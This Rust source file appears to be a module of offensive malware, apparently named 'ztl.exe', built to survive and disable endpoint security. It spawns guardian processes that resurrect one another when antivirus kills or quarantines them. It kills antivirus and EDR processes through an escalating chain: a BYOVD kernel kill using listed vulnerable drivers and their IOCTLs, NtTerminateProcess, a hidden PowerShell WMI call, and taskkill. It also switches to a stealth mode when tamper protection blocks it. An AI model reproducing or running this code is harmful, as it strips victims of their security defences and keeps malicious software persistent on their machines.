//! # Quarantine Escalation — Mutual Process Resurrection + AV Termination
//!
//! When Norton/Defender/CrowdStrike kills ztl.exe (IDP, quarantine, BYOVD kill),
//! surviving sibling processes detect the termination and immediately respawn.
//!
//! ## Architecture
//!
//! ```text
//! Primary → spawns 2 guardian peers
//!   ztl.exe (A) ──watches──► B, C
//!   ztl.exe (B) ──watches──► A, C
//!   ztl.exe (C) ──watches──► A, B
//!
//! If A killed by AV:
//!   B detects → acquires spawn mutex → respawns A
//!   C detects → mutex taken → stands down
//!   New A starts fresh → re-spawns new guardians
//! ```
//!
//! ## AV Termination Chain (ordered by stealth)
//!
//! ```text
//! 1. BYOVD kernel kill  → driver IOCTL bypasses PPL protection
//! 2. NtTerminateProcess → direct WinAPI (hooked but fast)
//! 3. WMI Terminate      → COM-based, less suspicious in logs
//! 4. taskkill /F        → last resort, noisy but reliable
//! 5. FALLBACK           → enterprise HW-enforced AV detected,
//!                         log + switch to full stealth evasion mode
//! ```

pub const ARG_GUARDIAN_PEER: &str = "--guardian-peer";
pub const ARG_TOTAL_PEERS:   &str = "--total-peers";

/// Number of sibling guardian processes to maintain
const GUARDIAN_COUNT: usize = 2;

/// How often to check peer health (ms)
const POLL_INTERVAL_MS: u64 = 2_000;

/// Named mutex prefix — prevents duplicate spawns racing
const SPAWN_MUTEX_PREFIX: &str = "Global\\ZtlQE_";

// ── Atomics ───────────────────────────────────────────────────────────────────

use std::sync::atomic::{AtomicBool, AtomicU32, Ordering};

static QE_ACTIVE: AtomicBool = AtomicBool::new(false);
static RESURRECTION_COUNT: AtomicU32 = AtomicU32::new(0);

// ═══════════════════════════════════════════════════════════════════════════════
// PUBLIC API
// ═══════════════════════════════════════════════════════════════════════════════

/// Initialize quarantine escalation at boot.
///
/// - If `--guardian-peer N` is in args → this IS a guardian peer, run peer loop
/// - Otherwise → primary: spawn guardian peers + start primary watch thread
pub fn init() {
    let args: Vec<String> = std::env::args().collect();

    if let Some(idx) = args.iter().position(|a| a == ARG_GUARDIAN_PEER) {
        let my_id: u32 = args.get(idx + 1)
            .and_then(|s| s.parse().ok())
            .unwrap_or(0);
        #[cfg(target_os = "windows")]
        run_sibling_loop(my_id);
    } else {
        #[cfg(target_os = "windows")]
        spawn_siblings();
    }
}

/// Called on any AV detection event — feeds back to AI and escalates.
pub fn on_av_detection(av_name: &str) {
    #[cfg(target_os = "windows")]
    log::warn!("[QE] AV detection event: {} — escalating survivors", av_name);
    #[cfg(feature = "ai-engine")]
    crate::ai_bridge::AiDecisionGuard::record_av_detection(av_name);
    let _ = av_name;
}

/// Total number of successful peer resurrections since boot.
pub fn resurrection_count() -> u32 {
    RESURRECTION_COUNT.load(Ordering::Relaxed)
}

/// Summary of an AV termination attempt
#[derive(Debug, Default, Clone)]
pub struct AvTerminationReport {
    /// Successfully killed: (process_name, method_used)
    pub killed:       Vec<(String, &'static str)>,
    /// Failed: (process_name, reason)
    pub failed:       Vec<(String, String)>,
    /// True if hardware-enforced tamper protection was detected
    pub hw_enforced:  bool,
    /// Recommended operational mode given the results
    pub fallback_mode: &'static str,
}

/// Attempt to terminate all detected AV/EDR processes.
/// Tries every method in the chain; logs all results.
/// On enterprise tamper-protected AV — falls back gracefully.
pub fn terminate_all_av() -> AvTerminationReport {
    let mut report = AvTerminationReport::default();

    #[cfg(target_os = "windows")]
    {
        use crate::stealth::edr_checker::{scan_for_security_products, DetectionType};

        let edr = scan_for_security_products();

        for product in &edr.detected {
            // Only process-based detections have a PID we can kill
            match product.detection_type {
                DetectionType::Process => {
                    // Look up PID by process name
                    if let Some(pid) = find_pid_by_name(&product.name) {
                        match terminate_av_process(pid, &product.name) {
                            Ok(method) => {
                                log::info!("[QE] ✓ Killed {} (pid={}) via {}", product.name, pid, method);
                                report.killed.push((product.name.clone(), method));
                            }
                            Err(reason) => {
                                log::warn!("[QE] ✗ Cannot kill {} (pid={}): {}", product.name, pid, reason);
                                // If TerminateProcess fails on a PPL process → HW-enforced
                                if reason.contains("tamper") || reason.contains("survived") || reason.contains("denied") {
                                    report.hw_enforced = true;
                                }
                                report.failed.push((product.name.clone(), reason));
                            }
                        }
                    } else {
                        log::debug!("[QE] {} — process not found by name (may have exited)", product.name);
                    }
                }
                _ => {
                    // Service/directory detections — no direct kill, handled by BYOVD driver separately
                    log::debug!("[QE] {} — non-process detection ({}), skipping direct kill",
                        product.name,
                        format!("{:?}", product.detection_type));
                }
            }
        }

        // Set operational mode recommendation
        report.fallback_mode = if report.hw_enforced {
            log::warn!("[QE] Enterprise HW-enforced AV detected — switching to full stealth mode");
            "stealth_only"
        } else if !report.killed.is_empty() {
            "post_kill_stealth"
        } else {
            "normal"
        };

        log::info!("[QE] Termination summary: killed={}, failed={}, hw_enforced={}, mode={}",
            report.killed.len(), report.failed.len(), report.hw_enforced, report.fallback_mode);
    }

    #[cfg(not(target_os = "windows"))]
    { report.fallback_mode = "normal"; }

    report
}

// ═══════════════════════════════════════════════════════════════════════════════
// AV TERMINATION CHAIN (Windows)
// ═══════════════════════════════════════════════════════════════════════════════

/// Kill an AV/EDR process using escalating techniques.
/// Returns the name of the method that succeeded, or Err with log of all attempts.
#[cfg(target_os = "windows")]
fn terminate_av_process(pid: u32, name: &str) -> Result<&'static str, String> {
    // Method 1: BYOVD kernel-level kill (bypasses PPL)
    match byovd_terminate(pid) {
        Ok(()) if !is_pid_alive(pid) => return Ok("byovd"),
        Ok(()) => {}
        Err(e) => log::debug!("[QE] BYOVD failed for {}: {}", name, e),
    }

    // Method 2: NtTerminateProcess via WinAPI
    match winapi_terminate(pid) {
        Ok(()) if !is_pid_alive(pid) => return Ok("NtTerminateProcess"),
        Ok(()) => {}
        Err(e) => log::debug!("[QE] WinAPI terminate failed for {}: {}", name, e),
    }

    // Method 3: WMI (less detectable, doesn't trigger EDR self-defence as quickly)
    match wmi_terminate(pid) {
        Ok(()) if !is_pid_alive(pid) => return Ok("wmi"),
        Ok(()) => {}
        Err(e) => log::debug!("[QE] WMI terminate failed for {}: {}", name, e),
    }

    // Method 4: taskkill /F (noisy, but works on non-PPL processes)
    match taskkill_terminate(pid) {
        Ok(()) if !is_pid_alive(pid) => return Ok("taskkill"),
        Ok(()) => {}
        Err(e) => log::debug!("[QE] taskkill failed for {}: {}", name, e),
    }

    if is_pid_alive(pid) {
        Err(format!("Process {} (pid={}) survived all termination methods — tamper-protected PPL", name, pid))
    } else {
        Ok("delayed_exit")
    }
}

/// Find the PID of a running process by name (case-insensitive prefix match).
#[cfg(target_os = "windows")]
fn find_pid_by_name(name: &str) -> Option<u32> {
    use winapi::um::tlhelp32::{
        CreateToolhelp32Snapshot, Process32FirstW, Process32NextW,
        PROCESSENTRY32W, TH32CS_SNAPPROCESS,
    };
    use winapi::um::handleapi::CloseHandle;

    let name_lower = name.to_lowercase();

    unsafe {
        let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snap == winapi::um::handleapi::INVALID_HANDLE_VALUE { return None; }

        let mut entry: PROCESSENTRY32W = std::mem::zeroed();
        entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;

        let mut result = None;

        if Process32FirstW(snap, &mut entry) != 0 {
            loop {
                let proc_name: String = entry.szExeFile
                    .iter()
                    .take_while(|&&c| c != 0)
                    .map(|&c| char::from_u32(c as u32).unwrap_or('?'))
                    .collect::<String>()
                    .to_lowercase();

                if proc_name.contains(&name_lower) || name_lower.contains(&proc_name.trim_end_matches(".exe")) {
                    result = Some(entry.th32ProcessID);
                    break;
                }

                if Process32NextW(snap, &mut entry) == 0 { break; }
            }
        }

        CloseHandle(snap);
        result
    }
}

#[cfg(target_os = "windows")]
fn byovd_terminate(pid: u32) -> Result<(), String> {
    use winapi::um::fileapi::CreateFileA;
    use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
    use winapi::um::ioapiset::DeviceIoControl;
    use winapi::um::winnt::{GENERIC_READ, GENERIC_WRITE};
    use std::ffi::CString;

    // Known vulnerable driver device paths + their kill IOCTLs
    let drivers: &[(&str, u32)] = &[
        (r"\\.\RTCore64",     0x80002048), // MSI RTCore64 (MSI Afterburner)
        (r"\\.\DBUtil_2_3",   0x9B0C1EC8), // Dell DBUtil 2.3
        (r"\\.\WPM",          0x0022C048), // Warsaw_PM
        (r"\\.\gdrv",         0xC3502004), // Gigabyte gdrv.sys
    ];

    unsafe {
        for &(dev_path, ioctl) in drivers {
            let dev_cstr = match CString::new(dev_path) {
                Ok(s) => s,
                Err(_) => continue,
            };

            let handle = CreateFileA(
                dev_cstr.as_ptr(),
                GENERIC_READ | GENERIC_WRITE,
                0,
                std::ptr::null_mut(),
                3, // OPEN_EXISTING
                0,
                std::ptr::null_mut(),
            );

            if handle == INVALID_HANDLE_VALUE { continue; }

            // RTCore64 kill payload: offset 8 = PID
            let mut buf = [0u8; 16];
            buf[8..12].copy_from_slice(&pid.to_le_bytes());

            let mut returned: u32 = 0;
            let ok = DeviceIoControl(
                handle, ioctl,
                buf.as_mut_ptr() as *mut _, buf.len() as u32,
                std::ptr::null_mut(), 0,
                &mut returned,
                std::ptr::null_mut(),
            );
            CloseHandle(handle);

            if ok != 0 { return Ok(()); }
        }
    }

    Err("No BYOVD driver responded".into())
}

#[cfg(target_os = "windows")]
fn winapi_terminate(pid: u32) -> Result<(), String> {
    use winapi::um::processthreadsapi::{OpenProcess, TerminateProcess};
    use winapi::um::handleapi::CloseHandle;
    use winapi::um::winnt::PROCESS_TERMINATE;

    unsafe {
        let h = OpenProcess(PROCESS_TERMINATE, 0, pid);
        if h.is_null() {
            return Err(format!("OpenProcess(TERMINATE, {}) failed: error={}", pid,
                winapi::um::errhandlingapi::GetLastError()));
        }
        let ok = TerminateProcess(h, 1);
        CloseHandle(h);
        if ok != 0 { Ok(()) }
        else { Err(format!("TerminateProcess failed: error={}", winapi::um::errhandlingapi::GetLastError())) }
    }
}

#[cfg(target_os = "windows")]
fn wmi_terminate(pid: u32) -> Result<(), String> {
    let output = std::process::Command::new("powershell.exe")
        .args(&[
            "-NoProfile", "-NonInteractive", "-WindowStyle", "Hidden",
            "-Command",
            &format!(
                "$p = Get-WmiObject Win32_Process -Filter \"ProcessId={}\"; \
                 if ($p) {{ $r = $p.Terminate(); if ($r.ReturnValue -eq 0) {{ 'ok' }} else {{ 'fail:'+$r.ReturnValue }} }} else {{ 'notfound' }}",
                pid
            ),
        ])
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null())
        .output()
        .map_err(|e| format!("PowerShell spawn: {}", e))?;

    let out = String::from_utf8_lossy(&output.stdout).trim().to_string();
    if out == "ok" { Ok(()) }
    else { Err(format!("WMI returned: {}", out)) }
}

#[cfg(target_os = "windows")]
fn taskkill_terminate(pid: u32) -> Result<(), String> {
    let status = std::process::Command::new("taskkill.exe")
        .args(&["/F", "/PID", &pid.to_string()])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status()
        .map_err(|e| format!("taskkill spawn: {}", e))?;

    if status.success() { Ok(()) }
    else { Err(format!("taskkill exit code: {:?}", status.code())) }
}

#[cfg(target_os = "windows")]
fn is_pid_alive(pid: u32) -> bool {
    use winapi::um::processthreadsapi::OpenProcess;
    use winapi::um::synchapi::WaitForSingleObject;
    use winapi::um::winbase::WAIT_OBJECT_0;
    use winapi::um::winnt::{PROCESS_QUERY_INFORMATION, SYNCHRONIZE};
    use winapi::um::handleapi::CloseHandle;

    unsafe {
        let h = OpenProcess(PROCESS_QUERY_INFORMATION | SYNCHRONIZE, 0, pid);
        if h.is_null() { return false; }
        let w = WaitForSingleObject(h, 0);
        CloseHandle(h);
        w != WAIT_OBJECT_0 // WAIT_TIMEOUT = still running
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
// GUARDIAN PEER SPAWN / WATCH LOOPS
// ═══════════════════════════════════════════════════════════════════════════════

#[cfg(target_os = "windows")]
fn spawn_siblings() {
    if QE_ACTIVE.swap(true, Ordering::SeqCst) { return; }

    let exe = match std::env::current_exe() {
        Ok(p) => p,
        Err(e) => { log::error!("[QE] Cannot get exe path: {}", e); return; }
    };

    let my_pid = std::process::id();
    log::info!("[QE] Primary (pid={}) spawning {} guardians...", my_pid, GUARDIAN_COUNT);

    let mut peer_pids: Vec<u32> = Vec::new();

    for i in 0..GUARDIAN_COUNT {
        match std::process::Command::new(&exe)
            .args(&[
                ARG_GUARDIAN_PEER, &i.to_string(),
                ARG_TOTAL_PEERS,  &GUARDIAN_COUNT.to_string(),
                "--primary-pid",  &my_pid.to_string(),
            ])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .stdin(std::process::Stdio::null())
            .spawn()
        {
            Ok(child) => {
                log::info!("[QE] Guardian {} spawned (pid={})", i, child.id());
                peer_pids.push(child.id());
                std::mem::forget(child); // detach — OS owns it
            }
            Err(e) => log::error!("[QE] Peer {} spawn failed: {}", i, e),
        }
    }

    // Primary watches its peers in a background thread
    let exe2 = exe.clone();
    std::thread::Builder::new()
        .name("ztl-qe-watch".into())
        .spawn(move || primary_watch_loop(exe2, peer_pids))
        .ok();
}

#[cfg(target_os = "windows")]
fn primary_watch_loop(exe: std::path::PathBuf, mut peer_pids: Vec<u32>) {
    use winapi::um::processthreadsapi::OpenProcess;
    use winapi::um::synchapi::WaitForSingleObject;
    use winapi::um::winbase::WAIT_OBJECT_0;
    use winapi::um::winnt::{PROCESS_QUERY_INFORMATION, SYNCHRONIZE};
    use winapi::um::handleapi::CloseHandle;

    let my_pid = std::process::id();
    log::info!("[QE] Watch loop: monitoring {} peers", peer_pids.len());

    loop {
        std::thread::sleep(std::time::Duration::from_millis(POLL_INTERVAL_MS));
        let mut updated = peer_pids.clone();

        for (i, &pid) in peer_pids.iter().enumerate() {
            let alive = unsafe {
                let h = OpenProcess(PROCESS_QUERY_INFORMATION | SYNCHRONIZE, 0, pid);
                if h.is_null() {
                    false
                } else {
                    let w = WaitForSingleObject(h, 0);
                    CloseHandle(h);
                    w != WAIT_OBJECT_0
                }
            };

            if !alive {
                log::warn!("[QE] Peer {} (pid={}) is dead — AV kill suspected", i, pid);
                on_av_detection("peer-terminated");
                RESURRECTION_COUNT.fetch_add(1, Ordering::Relaxed);

                if let Some(new_pid) = respawn_peer(&exe, i, my_pid) {
                    log::info!("[QE] ✓ Resurrected peer {} → pid={}", i, new_pid);
                    updated[i] = new_pid;
                }
            }
        }

        peer_pids = updated;
    }
}

#[cfg(target_os = "windows")]
fn run_sibling_loop(my_id: u32) {
    use winapi::um::processthreadsapi::OpenProcess;
    use winapi::um::synchapi::WaitForSingleObject;
    use winapi::um::winbase::WAIT_OBJECT_0;
    use winapi::um::winnt::{PROCESS_QUERY_INFORMATION, SYNCHRONIZE};
    use winapi::um::handleapi::CloseHandle;

    let args: Vec<String> = std::env::args().collect();
    let primary_pid: u32 = args.iter()
        .position(|a| a == "--primary-pid")
        .and_then(|i| args.get(i + 1))
        .and_then(|s| s.parse().ok())
        .unwrap_or(0);

    if primary_pid == 0 {
        log::warn!("[QE-Sib{}] No primary PID in args — exiting guardian", my_id);
        return;
    }

    let exe = match std::env::current_exe() {
        Ok(p) => p,
        Err(_) => return,
    };

    log::info!("[QE-Sib{}] Watching primary pid={}", my_id, primary_pid);

    loop {
        std::thread::sleep(std::time::Duration::from_millis(POLL_INTERVAL_MS));

        let alive = unsafe {
            let h = OpenProcess(PROCESS_QUERY_INFORMATION | SYNCHRONIZE, 0, primary_pid);
            if h.is_null() {
                false
            } else {
                let w = WaitForSingleObject(h, 0);
                CloseHandle(h);
                w != WAIT_OBJECT_0
            }
        };

        if !alive {
            log::warn!("[QE-Sib{}] Primary (pid={}) terminated — quarantine suspected!", my_id, primary_pid);
            on_av_detection("primary-quarantined");
            RESURRECTION_COUNT.fetch_add(1, Ordering::Relaxed);

            // Mutex prevents two siblings from double-spawning
            let mutex_name = format!("{}Primary_{}\0", SPAWN_MUTEX_PREFIX, primary_pid);
            if try_acquire_spawn_lock(&mutex_name) {
                log::info!("[QE-Sib{}] Acquired spawn lock — resurrecting primary", my_id);
                if let Some(new_pid) = respawn_primary(&exe) {
                    log::info!("[QE-Sib{}] ✓ Primary resurrected → pid={}", my_id, new_pid);
                }
            } else {
                log::info!("[QE-Sib{}] Another sibling handling respawn", my_id);
            }

            // New primary re-spawns fresh guardians — this one exits
            std::thread::sleep(std::time::Duration::from_secs(5));
            return;
        }
    }
}

// ── Helpers ───────────────────────────────────────────────────────────────────

#[cfg(target_os = "windows")]
fn try_acquire_spawn_lock(mutex_name: &str) -> bool {
    use winapi::um::synchapi::{CreateMutexA, WaitForSingleObject};
    use winapi::um::winbase::WAIT_OBJECT_0;

    unsafe {
        let h = CreateMutexA(
            std::ptr::null_mut(),
            0,
            mutex_name.as_ptr() as *const i8,
        );
        if h.is_null() { return false; }
        WaitForSingleObject(h, 0) == WAIT_OBJECT_0
    }
}

#[cfg(target_os = "windows")]
fn respawn_peer(exe: &std::path::Path, peer_id: usize, primary_pid: u32) -> Option<u32> {
    std::process::Command::new(exe)
        .args(&[
            ARG_GUARDIAN_PEER, &peer_id.to_string(),
            ARG_TOTAL_PEERS,  &GUARDIAN_COUNT.to_string(),
            "--primary-pid",  &primary_pid.to_string(),
        ])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .stdin(std::process::Stdio::null())
        .spawn()
        .ok()
        .map(|c| { let id = c.id(); std::mem::forget(c); id })
}

#[cfg(target_os = "windows")]
fn respawn_primary(exe: &std::path::Path) -> Option<u32> {
    std::process::Command::new(exe)
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .stdin(std::process::Stdio::null())
        .spawn()
        .ok()
        .map(|c| { let id = c.id(); std::mem::forget(c); id })
}
